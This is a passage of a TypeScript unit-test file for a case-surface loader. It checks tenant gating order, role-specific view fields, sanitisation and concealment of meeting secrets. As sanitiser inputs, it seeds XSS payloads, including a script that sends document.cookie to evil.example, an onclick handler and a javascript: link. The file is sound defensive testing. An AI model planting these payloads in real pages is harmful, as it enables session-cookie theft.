import { describe, it, expect, vi, beforeEach } from 'vitest';

/**
 * BAL-421 — unit tests for THE CASE SURFACE'S SINGLE LOADER.
 *
 * ⚠⚠ WHAT THIS FILE EXISTS TO PIN, IN ORDER OF IMPORTANCE:
 *
 *   1. THE TENANCY ORDER. `resolveCaseAccess` (membership) runs BEFORE
 *      `findByEngagementId` (case-type coherence), so the coherence check can never act as an
 *      EXISTENCE ORACLE. A cross-tenant id, a PROJECT engagement id and an unknown uuid must
 *      all produce the SAME `null` — and nothing below the gate may be read on a denial.
 *   2. THE LENS DISCRIMINANT. The client arm is CONSTRUCTED WITHOUT an `earnings` field and
 *      the expert arm without `canClose`, so neither is one bug away from carrying the other's
 *      data. `Object.hasOwn` is asserted, not `undefined`-ness — an absent field and a
 *      present-but-undefined field are different, and only the first is structural.
 *   3. `descriptionHtml` IS SANITISED AT READ. `case_engagements.description` has NO enforced
 *      write-side sanitisation, and `CaseHeader` is a client component that structurally
 *      cannot sanitise, so this pass is the only thing between a future client-supplied
 *      description and stored XSS.
 *   4. NO MEETING SECRET CROSSES THE PROJECTION BOUNDARY. `listMeetingsForContext` returns FULL
 *      rows carrying `dailyRoomName` and `joinUrl`; the fixture seeds both so the assertion
 *      cannot pass vacuously.
 *   5. VISIBILITY IS WIDER THAN THE ACT. An agency colleague SEES the whole case but may not
 *      ask the client to resolve it — `canRequestResolution` carries the capability term.
 *
 * The mappers it composes (`mapCaseConsultations`, `mapMessageRowToView`,
 * `mapConversationFileRowToView`, `mapActionItemNode`, `loadCaseFiles`, `sanitizeProjectHtml`,
 * `selectCaseNudge`) are all REAL. Only `@balo/db`, the tenancy gate, the capability resolver
 * and the realtime config probe are mocked.
 */

const ENGAGEMENT_ID = 'e0000000-0000-4000-8000-000000000001';
const USER_ID = 'u0000000-0000-4000-8000-000000000002';
const COMPANY_ID = 'c0000000-0000-4000-8000-000000000003';
const PROFILE_ID = 'p0000000-0000-4000-8000-000000000004';
const CONVERSATION_ID = 'v0000000-0000-4000-8000-000000000005';
const EXPERT_USER_ID = 'x0000000-0000-4000-8000-000000000006';
const NOW = new Date('2026-08-12T12:00:00Z');

vi.mock('server-only', () => ({}));

/**
 * ⚠ `cache()` NEUTRALISED TO IDENTITY. React's per-request memo has no request scope in a unit
 * test; making it explicit keeps every `it` an independent read instead of depending on
 * whatever React does outside a render.
 */
vi.mock('react', async (importOriginal) => {
  const actual = await importOriginal<typeof import('react')>();
  return { ...actual, cache: <T>(fn: T): T => fn };
});

const m = {
  listMeetings: vi.fn(),
  listActionItems: vi.fn(),
  findCompany: vi.fn(),
  findProfile: vi.fn(),
  findResolverSettings: vi.fn(),
  listMessagesPage: vi.fn(),
  listConversationFiles: vi.fn(),
  sumEarnings: vi.fn(),
  findUser: vi.fn(),
  findNames: vi.fn(),
  findAgency: vi.fn(),
  findCase: vi.fn(),
  findTranscripts: vi.fn(),
  listMeetingFiles: vi.fn(),
  findLiveProposals: vi.fn(),
  findProposalForAnswer: vi.fn(),
  countsLiveByMeetingIds: vi.fn(),
  listPartyDomains: vi.fn(),
  factsByMeetingIds: vi.fn(),
  ringFactsForMeetings: vi.fn(),
  inPlaceBookedStarts: vi.fn(),
  listProductIds: vi.fn(),
  findNewWorkEligibility: vi.fn(),
  findAwaitingExpertReply: vi.fn(),
  findBookable: vi.fn(),
  findOpenMissedCall: vi.fn(),
};

vi.mock('@balo/db', () => ({
  isTwoSidedParty: (party: unknown) => party === 'client' || party === 'expert',
  MEETING_FILE_LIST_LIMIT: 200,
  actionItemsRepository: { listByEngagement: (...a: unknown[]) => m.listActionItems(...a) },
  agenciesRepository: { getSummaryById: (...a: unknown[]) => m.findAgency(...a) },
  caseEngagementsRepository: {
    findByEngagementId: (...a: unknown[]) => m.findCase(...a),
    listProductIds: (...a: unknown[]) => m.listProductIds(...a),
    findAwaitingExpertReply: (...a: unknown[]) => m.findAwaitingExpertReply(...a),
  },
  caseMissedCallsRepository: {
    findOpenForCase: (...a: unknown[]) => m.findOpenMissedCall(...a),
  },
  companiesRepository: { findNameById: (...a: unknown[]) => m.findCompany(...a) },
  conversationsRepository: {
    listMessagesPage: (...a: unknown[]) => m.listMessagesPage(...a),
    listFiles: (...a: unknown[]) => m.listConversationFiles(...a),
  },
  creditSessionsRepository: {
    sumExpertEarningsForEngagement: (...a: unknown[]) => m.sumEarnings(...a),
  },
  expertsRepository: {
    findDisplayProfileById: (...a: unknown[]) => m.findProfile(...a),
    findResolverSettings: (...a: unknown[]) => m.findResolverSettings(...a),
    findNewWorkEligibility: (...a: unknown[]) => m.findNewWorkEligibility(...a),
    findBookable: (...a: unknown[]) => m.findBookable(...a),
  },
  meetingContextsRepository: { listMeetingsForContext: (...a: unknown[]) => m.listMeetings(...a) },
  meetingFilesRepository: { listByMeeting: (...a: unknown[]) => m.listMeetingFiles(...a) },
  meetingGuestsRepository: {
    countsLiveByMeetingIds: (...a: unknown[]) => m.countsLiveByMeetingIds(...a),
  },
  meetingPresenceRepository: {
    factsByMeetingIds: (...a: unknown[]) => m.factsByMeetingIds(...a),
  },
  meetingRingsRepository: {
    listFactsForMeetings: (...a: unknown[]) => m.ringFactsForMeetings(...a),
    listInPlaceBookedStarts: (...a: unknown[]) => m.inPlaceBookedStarts(...a),
  },
  partyDomainsRepository: { listByParty: (...a: unknown[]) => m.listPartyDomains(...a) },
  rescheduleProposalsRepository: {
    findLivePendingByMeetingIds: (...a: unknown[]) => m.findLiveProposals(...a),
    findPendingForAnswer: (...a: unknown[]) => m.findProposalForAnswer(...a),
  },
  transcriptsRepository: { findByMeetingIds: (...a: unknown[]) => m.findTranscripts(...a) },
  usersRepository: {
    findDisplayById: (...a: unknown[]) => m.findUser(...a),
    findNamesByIds: (...a: unknown[]) => m.findNames(...a),
  },
}));

const mockResolveCaseAccess = vi.fn();
vi.mock('@/lib/cases/resolve-case-access', () => ({
  resolveCaseAccess: (...a: unknown[]) => mockResolveCaseAccess(...a),
}));

const mockHasEngagementCapability = vi.fn();
vi.mock('@/lib/authz/engagement', () => ({
  hasEngagementCapability: (...a: unknown[]) => mockHasEngagementCapability(...a),
}));

// BAL-410 — the MEMBERSHIP axis, mocked at its own seam. The client cancel flag is the first
// capability-derived flag on the client arm, and it deliberately does NOT share the engagement
// mock above: the two lenses are on two different axes.
const mockHasCapability = vi.fn();
vi.mock('@/lib/authz', () => ({
  hasCapability: (...a: unknown[]) => mockHasCapability(...a),
}));

// The done-toggle holder set has its own suite; mocked here so it neither needs the authz
// module's constants nor perturbs the per-axis call counts asserted below.
const mockMayToggle = vi.fn();
vi.mock('@/lib/cases/may-toggle-case-action-items', () => ({
  mayToggleCaseActionItems: (...a: unknown[]) => mockMayToggle(...a),
}));

const mockIsRealtimeConfigured = vi.fn();
vi.mock('@/lib/realtime/ably-server', () => ({
  isRealtimeConfigured: () => mockIsRealtimeConfigured(),
}));

// The rating-card read is a SEPARATE seam from everything above: this file proves
// only WHEN `loadCase` calls it and with WHAT arguments, never its own internal
// branching (that's `read-rating-card.test.ts`'s job).
const mockReadRatingCard = vi.fn();
vi.mock('@/lib/reviews/read-rating-card', () => ({
  readRatingCard: (...a: unknown[]) => mockReadRatingCard(...a),
}));

const PEOPLE_GROUPS = [
  {
    side: 'client' as const,
    label: 'Northwind Industrial',
    people: [{ key: 'p0', name: 'You', isViewer: true }],
    unnamedGuestCount: 0,
  },
];
const mockLoadCasePeople = vi.fn();
vi.mock('./load-case-people', () => ({
  loadCasePeople: (...a: unknown[]) => mockLoadCasePeople(...a),
}));

import { dailyRoomNameForMeeting } from '@balo/shared/meetings';
import { loadCase } from './load-case';
import { log } from '@/lib/logging';
import { buildReviewCaptureSeeds } from '@/test/fixtures/review-capture-seeds';
import type { CaseSurfaceView } from '@/lib/cases/case-view-types';

// ── fixtures ──────────────────────────────────────────────────────────────────────────────

interface Access {
  lens: 'client' | 'expert';
  engagementId: string;
  companyId: string;
  expertProfileId: string;
  engagementStatus: string;
  conversationId: string;
  conversationWritable: boolean;
}

function access(over: Partial<Access> = {}): Access {
  return {
    lens: 'client',
    engagementId: ENGAGEMENT_ID,
    companyId: COMPANY_ID,
    expertProfileId: PROFILE_ID,
    engagementStatus: 'active',
    conversationId: CONVERSATION_ID,
    conversationWritable: true,
    ...over,
  };
}

/**
 * ⚠ THE FIXTURE SEEDS THE SECRETS ON PURPOSE. `dailyRoomName` and `joinUrl` are what a full
 * `Meeting` row carries; without them in the fixture, "no secret crosses the boundary" would
 * pass vacuously.
 *
 * ⚠ BAL-581 — THE DERIVED NAME, NOT AN ARBITRARY LITERAL. `isMeetingVenueReady` requires
 * `dailyRoomName === dailyRoomNameForMeeting(id)`, so a fixture meaning "a normally booked,
 * ready meeting" must stamp the room this `id` would actually derive — an arbitrary literal like
 * the old `'room-secret-abc'` would make every upcoming fixture read as NOT ready.
 */
function meeting(id: string, over: Record<string, unknown> = {}): Record<string, unknown> {
  const roomName = dailyRoomNameForMeeting(id);
  return {
    id,
    status: 'ended',
    outcome: 'completed',
    scheduledStart: new Date('2026-07-29T04:00:00Z'),
    // BAL-409 — `selectNextScheduled` now reads `scheduledEnd` too (for the reschedule
    // dialog's duration pin), so every fixture needs one even where the test cares only
    // about `scheduledStart`. One hour, matching this file's other explicit durations.
    scheduledEnd: new Date('2026-07-29T05:00:00Z'),
    startedAt: new Date('2026-07-29T04:14:00Z'),
    endedAt: new Date('2026-07-29T04:59:00Z'),
    dailyRoomName: roomName,
    joinUrl: `https://balo.daily.co/${roomName}`,
    ...over,
  };
}

/** A profile fat with columns a bare relational hydrate would return. */
const FAT_PROFILE = {
  userId: EXPERT_USER_ID,
  agencyId: null,
  type: 'freelancer',
  headline: 'Salesforce CPQ specialist',
  // Already gated by `findDisplayProfileById`: non-null only when `/experts/amara` resolves.
  publicProfileUsername: 'amara',
  rateCents: 33_700,
  // BAL-422 — already a NUMBER here: `findDisplayProfileById` parses the `numeric` column.
  ratingAverage: 4.3,
  ratingCount: 2,
};

const OPEN_CASE = {
  engagementId: ENGAGEMENT_ID,
  deliveringAgencyId: null,
  title: 'Flow interview loop',
  description: '<p>We need the approval flow reviewed.</p>',
  createdAt: new Date('2026-07-01T09:00:00Z'),
  closedAt: null,
  closeReason: null,
  resolutionRequestedAt: null,
};

function seed(over: { access?: Partial<Access>; caseRow?: Record<string, unknown> } = {}): void {
  vi.clearAllMocks();
  mockResolveCaseAccess.mockResolvedValue(access(over.access));
  mockHasEngagementCapability.mockResolvedValue(true);
  mockHasCapability.mockResolvedValue(true);
  mockMayToggle.mockResolvedValue(true);
  mockIsRealtimeConfigured.mockReturnValue(true);
  m.findCase.mockResolvedValue({ ...OPEN_CASE, ...over.caseRow });
  m.listMeetings.mockResolvedValue([meeting('m1')]);
  m.listActionItems.mockResolvedValue([]);
  m.findCompany.mockResolvedValue({ id: COMPANY_ID, name: 'Northwind Industrial' });
  m.findProfile.mockResolvedValue(FAT_PROFILE);
  m.findResolverSettings.mockResolvedValue({ availableForWork: true });
  m.listMessagesPage.mockResolvedValue({ messages: [], hasEarlier: false });
  m.listConversationFiles.mockResolvedValue([]);
  m.sumEarnings.mockResolvedValue({
    state: 'not_yet',
    finalizedSessionCount: 0,
    pendingSessionCount: 0,
    earningsAudMinor: null,
  });
  // ⚠ ID-AWARE: this repository answers for BOTH the viewer and the delivering expert, and a
  // single blanket value would make "the counterparty is named correctly" pass vacuously.
  m.findUser.mockImplementation((id: string) =>
    Promise.resolve(
      id === USER_ID
        ? { firstName: 'Dana', lastName: 'Whitfield', avatarUrl: null }
        : { firstName: 'Amara', lastName: 'Okafor', avatarUrl: null }
    )
  );
  m.findNames.mockResolvedValue([]);
  m.findAgency.mockResolvedValue(undefined);
  m.findTranscripts.mockResolvedValue(new Map());
  m.listMeetingFiles.mockResolvedValue([]);
  m.findLiveProposals.mockResolvedValue([]);
  m.findProposalForAnswer.mockResolvedValue(undefined);
  m.countsLiveByMeetingIds.mockResolvedValue([]);
  m.listPartyDomains.mockResolvedValue([]);
  m.factsByMeetingIds.mockResolvedValue(new Map());
  m.ringFactsForMeetings.mockResolvedValue([]);
  m.inPlaceBookedStarts.mockResolvedValue([]);
  m.listProductIds.mockResolvedValue([]);
  m.findNewWorkEligibility.mockResolvedValue({ eligible: true });
  m.findAwaitingExpertReply.mockResolvedValue(undefined);
  m.findBookable.mockResolvedValue(true);
  m.findOpenMissedCall.mockResolvedValue(undefined);
  mockReadRatingCard.mockResolvedValue(null);
  mockLoadCasePeople.mockResolvedValue(PEOPLE_GROUPS);
}

/** Load and assert non-null, so each test can read the view without re-narrowing. */
async function loadOrThrow(): Promise<CaseSurfaceView> {
  const view = await loadCase(ENGAGEMENT_ID, USER_ID, NOW);
  if (view === null) throw new Error('expected the case to load');
  return view;
}

beforeEach(() => {
  seed();
});

// ── 1. the tenancy order ──────────────────────────────────────────────────────────────────

/**
 * ⚠⚠ STEP 2 SITS AFTER STEP 1 SO IT CAN NEVER BE AN EXISTENCE ORACLE. Both
 * `meeting_contexts.context_id` and `conversation_contexts.context_id` have NO FK and NO RLS,
 * so an unchecked id from the URL resolves to another tenant's rows and every read below would
 * return them verbatim.
 */
describe('loadCase — the tenancy order IS the contract', () => {
  it('runs the MEMBERSHIP gate first, and reads NOTHING when it denies', async () => {
    mockResolveCaseAccess.mockResolvedValue(null);

    expect(await loadCase(ENGAGEMENT_ID, USER_ID, NOW)).toBeNull();
    // Not merely "the coherence check did not run" — NO seam is touched at all.
    expect(m.findCase).not.toHaveBeenCalled();
    expect(m.listMeetings).not.toHaveBeenCalled();
    expect(m.listMessagesPage).not.toHaveBeenCalled();
    expect(m.listConversationFiles).not.toHaveBeenCalled();
  });

  it('passes the engagement id and viewer to the gate verbatim', async () => {
    await loadCase(ENGAGEMENT_ID, USER_ID, NOW);
    expect(mockResolveCaseAccess).toHaveBeenCalledWith(ENGAGEMENT_ID, USER_ID);
  });

  /**
   * ⚠⚠ THE ANTI-ORACLE ASSERTION. A stranger must not be able to distinguish "a project
   * engagement" from "someone else's case" from "no such uuid" by response alone.
   */
  it('gives a CROSS-TENANT id, a PROJECT engagement id and an UNKNOWN uuid the SAME null', async () => {
    // Cross-tenant / no-capability: the gate refuses.
    seed();
    mockResolveCaseAccess.mockResolvedValue(null);
    const crossTenant = await loadCase(ENGAGEMENT_ID, USER_ID, NOW);

    // A PROJECT engagement: the gate passes (it is a real engagement the viewer can reach),
    // but the case-type coherence check finds no `case_engagements` row.
    seed();
    m.findCase.mockResolvedValue(undefined);
    const projectEngagement = await loadCase(ENGAGEMENT_ID, USER_ID, NOW);

    // An unknown uuid: the gate refuses, indistinguishably from cross-tenant.
    seed();
    mockResolveCaseAccess.mockResolvedValue(null);
    const unknown = await loadCase('11111111-2222-4333-8444-555555555555', USER_ID, NOW);

    expect(crossTenant).toBeNull();
    expect(projectEngagement).toBeNull();
    expect(unknown).toBeNull();
  });

  it('reads no meeting or conversation row for a NON-case engagement', async () => {
    m.findCase.mockResolvedValue(undefined);
    expect(await loadCase(ENGAGEMENT_ID, USER_ID, NOW)).toBeNull();
    expect(m.listMeetings).not.toHaveBeenCalled();
    expect(m.listMessagesPage).not.toHaveBeenCalled();
  });

  it('scopes the meeting read to the CASE context and the gate-validated id', async () => {
    await loadOrThrow();
    expect(m.listMeetings).toHaveBeenCalledWith('case', ENGAGEMENT_ID);
  });

  it('reads the thread with the FULL scope, STATED rather than defaulted', async () => {
    await loadOrThrow();
    expect(m.listMessagesPage).toHaveBeenCalledWith({
      conversationId: CONVERSATION_ID,
      scope: { kind: 'full' },
      limit: 30,
    });
    expect(m.listConversationFiles).toHaveBeenCalledWith(CONVERSATION_ID, { kind: 'full' });
  });

  /**
   * ⚠ Request-share card messages are request-surface only; the case loader
   * must NOT opt in, so the repository's fail-closed default keeps them out of the case panel.
   */
  it('does not opt in to request-share cards', async () => {
    await loadOrThrow();
    const [call] = m.listMessagesPage.mock.calls;
    expect(call?.[0]).not.toHaveProperty('includeRequestFileShares');
  });

  it('uses the conversation id FROM THE GATE, never the engagement id', async () => {
    seed({ access: { conversationId: 'gate-owned-conversation' } });
    await loadOrThrow();
    expect(m.listMessagesPage).toHaveBeenCalledWith(
      expect.objectContaining({ conversationId: 'gate-owned-conversation' })
    );
  });
});

// ── 2. the lens discriminant ──────────────────────────────────────────────────────────────

describe('loadCase — the lens is a DISCRIMINANT, not a flag', () => {
  it('CLIENT arm has NO earnings field at all, and carries canClose', async () => {
    const view = await loadOrThrow();
    expect(view.lens).toBe('client');
    // Structural absence, not `undefined` — a client-lens view cannot HOLD an earnings figure.
    expect(Object.hasOwn(view, 'earnings')).toBe(false);
    expect(Object.hasOwn(view, 'canRequestResolution')).toBe(false);
    expect(view).toMatchObject({ canClose: true });
  });

  it('never even READS the earnings aggregate on the client lens', async () => {
    await loadOrThrow();
    expect(m.sumEarnings).not.toHaveBeenCalled();
  });

  it('EXPERT arm has NO canClose — only a client may close a case (BAL-417)', async () => {
    seed({ access: { lens: 'expert' } });
    const view = await loadOrThrow();
    expect(view.lens).toBe('expert');
    expect(Object.hasOwn(view, 'canClose')).toBe(false);
    expect(Object.hasOwn(view, 'earnings')).toBe(true);
  });

  it('canClose is FALSE on a closed case — there is nothing left to close', async () => {
    seed({ caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' } });
    const view = await loadOrThrow();
    expect(view).toMatchObject({ lens: 'client', canClose: false });
  });
});

// ── projectConversion (BAL-589) ──────────────────────────────────────────────────────────

describe('loadCase — projectConversion (the "Convert to project" mount\'s prefill + gate)', () => {
  it("CLIENT arm carries the case's live products and the real eligibility answer", async () => {
    m.listProductIds.mockResolvedValue(['prod-1', 'prod-2']);
    m.findNewWorkEligibility.mockResolvedValue({ eligible: true });

    const view = await loadOrThrow();

    expect(view).toMatchObject({
      lens: 'client',
      projectConversion: { productIds: ['prod-1', 'prod-2'], expertAvailableForWork: true },
    });
    expect(m.listProductIds).toHaveBeenCalledWith(ENGAGEMENT_ID);
    expect(m.findNewWorkEligibility).toHaveBeenCalledWith(PROFILE_ID);
  });

  it('an INELIGIBLE expert gives expertAvailableForWork: false — never the case-party-card hardcode', async () => {
    m.findNewWorkEligibility.mockResolvedValue({
      eligible: false,
      reason: 'not_available',
    });

    const view = await loadOrThrow();

    expect(view).toMatchObject({
      lens: 'client',
      projectConversion: { expertAvailableForWork: false },
    });
  });

  it('EXPERT arm has NO projectConversion field at all, and never reads either source', async () => {
    seed({ access: { lens: 'expert' } });
    const view = await loadOrThrow();

    expect(view.lens).toBe('expert');
    expect(Object.hasOwn(view, 'projectConversion')).toBe(false);
    expect(m.listProductIds).not.toHaveBeenCalled();
    expect(m.findNewWorkEligibility).not.toHaveBeenCalled();
  });
});

/**
 * ⚠⚠ VISIBILITY IS DELIBERATELY WIDER THAN THE ACT (ADR-1046 §7). `resolveCaseAccess` admits
 * ANY live agency member, INCLUDING agency role `expert`; the ENGAGEMENT axis does not. Deriving
 * this flag from the lens alone rendered a button that always failed with a bare permission
 * error — the one dead-end CTA on a surface whose rule is "an absent action beats a dead one".
 */
describe('loadCase — canRequestResolution carries the CAPABILITY term, not just the lens', () => {
  it('is FALSE for an agency colleague who can SEE the case but lacks MANAGE_ENGAGEMENT', async () => {
    seed({ access: { lens: 'expert' } });
    mockHasEngagementCapability.mockResolvedValue(false);

    const view = await loadOrThrow();

    // They still get the WHOLE surface — visibility is not narrowed.
    expect(view).toMatchObject({ lens: 'expert', canRequestResolution: false });
    expect(view.header.title).toBe('Flow interview loop');
    expect(view.consultations).toHaveLength(1);
  });

  it('is TRUE for the delivering expert on an open, unasked case', async () => {
    seed({ access: { lens: 'expert' } });
    const view = await loadOrThrow();
    expect(view).toMatchObject({ canRequestResolution: true });
  });

  it('resolves the capability on the ENGAGEMENT axis, scoped to this case', async () => {
    seed({ access: { lens: 'expert' } });
    await loadOrThrow();
    expect(mockHasEngagementCapability).toHaveBeenCalledWith({ id: USER_ID }, 'manage_engagement', {
      contextType: 'case',
      contextId: ENGAGEMENT_ID,
    });
  });

  it('is FALSE on a CLOSED case, without resolving any capability', async () => {
    seed({
      access: { lens: 'expert' },
      caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
    });
    const view = await loadOrThrow();
    expect(view).toMatchObject({ canRequestResolution: false });
    expect(mockHasEngagementCapability).not.toHaveBeenCalled();
  });

  it('is FALSE when a resolution has ALREADY been asked for — no second ask, and its OWN capability call is skipped', async () => {
    seed({
      access: { lens: 'expert' },
      caseRow: { resolutionRequestedAt: new Date('2026-08-10T00:00:00Z') },
    });
    const view = await loadOrThrow();
    expect(view).toMatchObject({ canRequestResolution: false });
    // `mayRequestResolution`'s OWN capability call is short-circuited by
    // `resolutionRequestedAt === null` being false, before it ever awaits — same as the CLOSED
    // case above. Fix round 1 item 18 added a SEPARATE `canManageReschedule` flag with a
    // DIFFERENT (broader) short-circuit condition (`isOpen` alone — Withdraw eligibility does
    // not care whether a resolution was already asked for), so on an OPEN case it legitimately
    // calls the capability once on its own.
    expect(mockHasEngagementCapability).toHaveBeenCalledTimes(1);
  });
});

// ── 3. sanitisation ───────────────────────────────────────────────────────────────────────

/**
 * ⚠⚠ LOAD-BEARING, NOT BELT-AND-BRACES. `case_engagements.description` has NO enforced
 * write-side sanitisation and `CaseHeader` is a client component that cannot sanitise, so this
 * server-side pass is the only guard between a future client-supplied description (BAL-400
 * booking) and stored XSS.
 */
describe('loadCase — descriptionHtml is SANITISED at read', () => {
  it('strips a <script> tag that a raw description carried', async () => {
    seed({
      caseRow: {
        description:
          '<p>Review this</p><script>fetch("https://evil.example?c="+document.cookie)</script>',
      },
    });
    const view = await loadOrThrow();

    expect(view.header.descriptionHtml).not.toContain('<script');
    expect(view.header.descriptionHtml).not.toContain('evil.example');
    // The legitimate content survives — this is sanitisation, not blanket escaping.
    expect(view.header.descriptionHtml).toContain('Review this');
  });

  it('strips an inline event handler while keeping the element', async () => {
    seed({ caseRow: { description: '<p onclick="steal()">Approval flow</p>' } });
    const view = await loadOrThrow();
    expect(view.header.descriptionHtml).not.toContain('onclick');
    expect(view.header.descriptionHtml).toContain('Approval flow');
  });

  it('strips a javascript: URL from a link', async () => {
    seed({ caseRow: { description: '<p><a href="javascript:alert(1)">click</a></p>' } });
    const view = await loadOrThrow();
    expect(view.header.descriptionHtml).not.toContain('javascript:');
  });
});

// ── 4. the projection boundary ────────────────────────────────────────────────────────────

/**
 * ⚠ NO MEETING ROW CROSSES TO THE CLIENT. `listMeetingsForContext` returns FULL rows carrying
 * `dailyRoomName` and `joinUrl`; they are consumed here and narrowed by `mapCaseConsultations`,
 * and never composed into the view.
 */
describe('loadCase — no meeting secret and no rate crosses the projection boundary', () => {
  it('omits dailyRoomName and joinUrl from the ENTIRE serialised view', async () => {
    const view = await loadOrThrow();
    const serialised = JSON.stringify(view);

    expect(serialised).not.toContain(dailyRoomNameForMeeting('m1'));
    expect(serialised).not.toContain('daily.co');
    expect(serialised).not.toContain('joinUrl');
    expect(serialised).not.toContain('dailyRoomName');
    // BAL-581 — `roomReady` IS the one venue fact that crosses, and it is a boolean only.
    expect(serialised).toContain('roomReady');
    // The consultation itself IS present, so the assertion is not passing by emptiness.
    expect(view.consultations).toHaveLength(1);
  });

  it('omits the UN-MARKED-UP consultant rate, which would leak the Balo margin', async () => {
    const view = await loadOrThrow();
    expect(JSON.stringify(view)).not.toContain('33700');
    expect(JSON.stringify(view)).not.toContain('rateCents');
  });

  it('gives each consultation only its narrowed row shape', async () => {
    const view = await loadOrThrow();
    const [row] = view.consultations;
    if (row === undefined) throw new Error('expected one consultation');
    expect([...Object.keys(row)].sort()).toEqual(
      [
        'actionItemCount',
        'callNowNote',
        'canCancel',
        'canInvite',
        'canProposeReschedule',
        'canReschedule',
        'durationMinutes',
        'fileCount',
        'guestCount',
        'hasRecording',
        'hasTranscript',
        'live',
        'meetingId',
        'ordinal',
        'recapHref',
        'roomReady',
        'scheduledMinutes',
        'scheduledStartIso',
        'startedAtIso',
        'state',
      ].sort()
    );
  });
});

// ── 5. the assembled view ─────────────────────────────────────────────────────────────────

describe('loadCase — the header', () => {
  it('reports the open case with its counts and no closed note', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1'),
      meeting('m2', { status: 'cancelled', outcome: null }),
    ]);
    const view = await loadOrThrow();
    expect(view.header).toMatchObject({
      title: 'Flow interview loop',
      isOpen: true,
      closeReason: null,
      closedAtIso: null,
      closedNote: null,
      consultationCount: 2,
      heldConsultationCount: 1,
      openedAtIso: OPEN_CASE.createdAt.toISOString(),
    });
  });

  it('names the DATE a manually resolved case was closed', async () => {
    const closedAt = new Date('2026-08-01T00:00:00Z');
    seed({ caseRow: { closedAt, closeReason: 'resolved' } });
    const view = await loadOrThrow();
    expect(view.header.isOpen).toBe(false);
    expect(view.header.closedAtIso).toBe(closedAt.toISOString());
    expect(view.header.closedNote).toContain('Everything here stays available.');
    expect(view.header.closedNote).not.toContain('automatically');
  });

  it('uses DIFFERENT copy for an auto-closed case — the two reasons stay distinct', async () => {
    const closedAt = new Date('2026-08-01T00:00:00Z');
    seed({ caseRow: { closedAt, closeReason: 'auto_inactive' } });
    const view = await loadOrThrow();
    expect(view.header.closedNote).toBe(
      'Closed automatically after 30 days with no consultations, bookings or messages. Everything stays available.'
    );
  });
});

describe('loadCase — the counterparty, per lens', () => {
  it('CLIENT lens names the delivering expert and links to their profile', async () => {
    const view = await loadOrThrow();
    expect(view.party).toEqual({
      name: 'Amara Okafor',
      headline: 'Salesforce CPQ specialist',
      orgLabel: null,
      avatarUrl: null,
      initials: 'AO',
      profileHref: '/experts/amara',
      availableForWork: true,
      // ⚠ BAL-422 — the client lens carries the delivering expert's REAL aggregate. Note
      // this is a `toEqual`, so it ALSO pins that `rateCents` (on FAT_PROFILE) never
      // reaches the party view: the exhaustive shape is the concealment assertion.
      ratingAverage: 4.3,
      ratingCount: 2,
    });
  });

  it('CLIENT lens carries the expert pause switch; the expert lens never reads it', async () => {
    m.findResolverSettings.mockResolvedValue({ availableForWork: false });
    const client = await loadOrThrow();
    expect(client.party.availableForWork).toBe(false);

    m.findResolverSettings.mockClear();
    seed({ access: { lens: 'expert' } });
    m.findResolverSettings.mockResolvedValue({ availableForWork: false });
    const expert = await loadOrThrow();
    expect(expert.party.availableForWork).toBe(true);
    expect(m.findResolverSettings).not.toHaveBeenCalled();
  });

  /** ⚠ NULL MEANS NO REVIEWS — never coalesced to 0, which would fabricate a bad score. */
  it('passes a null rating through as null for an unrated expert', async () => {
    m.findProfile.mockResolvedValue({ ...FAT_PROFILE, ratingAverage: null, ratingCount: 0 });
    const view = await loadOrThrow();
    expect(view.party.ratingAverage).toBeNull();
    expect(view.party.ratingCount).toBe(0);
  });

  /** ⚠ `publicProfileUsername` is null whenever `/experts/{username}` would 404 (no username,
   *  unapproved, unsearchable, or a suspended/deleted owner) — then NOTHING links there: not
   *  the name, not the org line, and no book-again CTA. */
  it('links NOTHING to the profile when the public profile does not resolve', async () => {
    m.findProfile.mockResolvedValue({ ...FAT_PROFILE, publicProfileUsername: null });
    const view = await loadOrThrow();
    expect(view.party.profileHref).toBeNull();
    expect(view.header.counterpartyOrgHref).toBeNull();
  });

  it('CLIENT lens links the org line for an INDEPENDENT expert — the label IS the person', async () => {
    const view = await loadOrThrow();
    expect(view.header.counterpartyOrgLabel).toBe('Amara Okafor');
    expect(view.header.counterpartyOrgHref).toBe('/experts/amara');
  });

  it('shows the AGENCY as the org label when the expert delivers through one', async () => {
    m.findProfile.mockResolvedValue({ ...FAT_PROFILE, agencyId: 'agency-1', type: 'agency' });
    m.findCase.mockResolvedValue({ ...OPEN_CASE, deliveringAgencyId: 'agency-1' });
    m.findAgency.mockResolvedValue({ id: 'agency-1', name: 'CloudPeak' });
    const view = await loadOrThrow();
    expect(view.party.orgLabel).toBe('CloudPeak');
    expect(view.header.counterpartyOrgLabel).toBe('CloudPeak');
    // An agency has no page: the org line stays unlinked while the person still links.
    expect(view.header.counterpartyOrgHref).toBeNull();
    expect(view.party.profileHref).toBe('/experts/amara');
  });

  /**
   * ⚠⚠ BAL-410 / CLAUDE.md ATTRIBUTION-BY-TENSE. `counterpartyPartyLabel` feeds PROSPECTIVE copy
   * ("… will see the slot open up again"), which must name the PARTY. This is the assertion whose
   * ABSENCE let the cancel dialog ship naming the person: the agency test above pinned
   * `orgLabel` only, and `counterpartyFirstName` stays `'Amara'` in this very scenario.
   *
   * The two halves are asserted TOGETHER on purpose — the rule is not "always the agency", it is
   * "the agency, or the person's own name when they are INDEPENDENT", and only the pair pins that.
   */
  it('⚠ names the AGENCY as the prospective party label for an agency-delivered case', async () => {
    m.findProfile.mockResolvedValue({ ...FAT_PROFILE, agencyId: 'agency-1', type: 'agency' });
    m.findCase.mockResolvedValue({ ...OPEN_CASE, deliveringAgencyId: 'agency-1' });
    m.findAgency.mockResolvedValue({ id: 'agency-1', name: 'CloudPeak' });

    const view = await loadOrThrow();

    expect(view.counterpartyPartyLabel).toBe('CloudPeak');
    // The person's name is still available — for the conversation's person-addressed register.
    expect(view.conversation.counterpartyFirstName).toBe('Amara');
  });

  it('⚠ names the PERSON as the prospective party label for an INDEPENDENT expert', async () => {
    // FAT_PROFILE is `type: 'freelancer'`, `agencyId: null` — the independent case.
    const view = await loadOrThrow();

    expect(view.counterpartyPartyLabel).toBe('Amara Okafor');
  });

  it('EXPERT lens names the client COMPANY as the prospective party label', async () => {
    seed({ access: { lens: 'expert' } });

    const view = await loadOrThrow();

    expect(view.counterpartyPartyLabel).toBe('Northwind Industrial');
  });

  /**
   * ⚠⚠ THE EXPERT LENS NAMES THE COMPANY, NOT A PERSON. Client-side rights sit on COMPANY
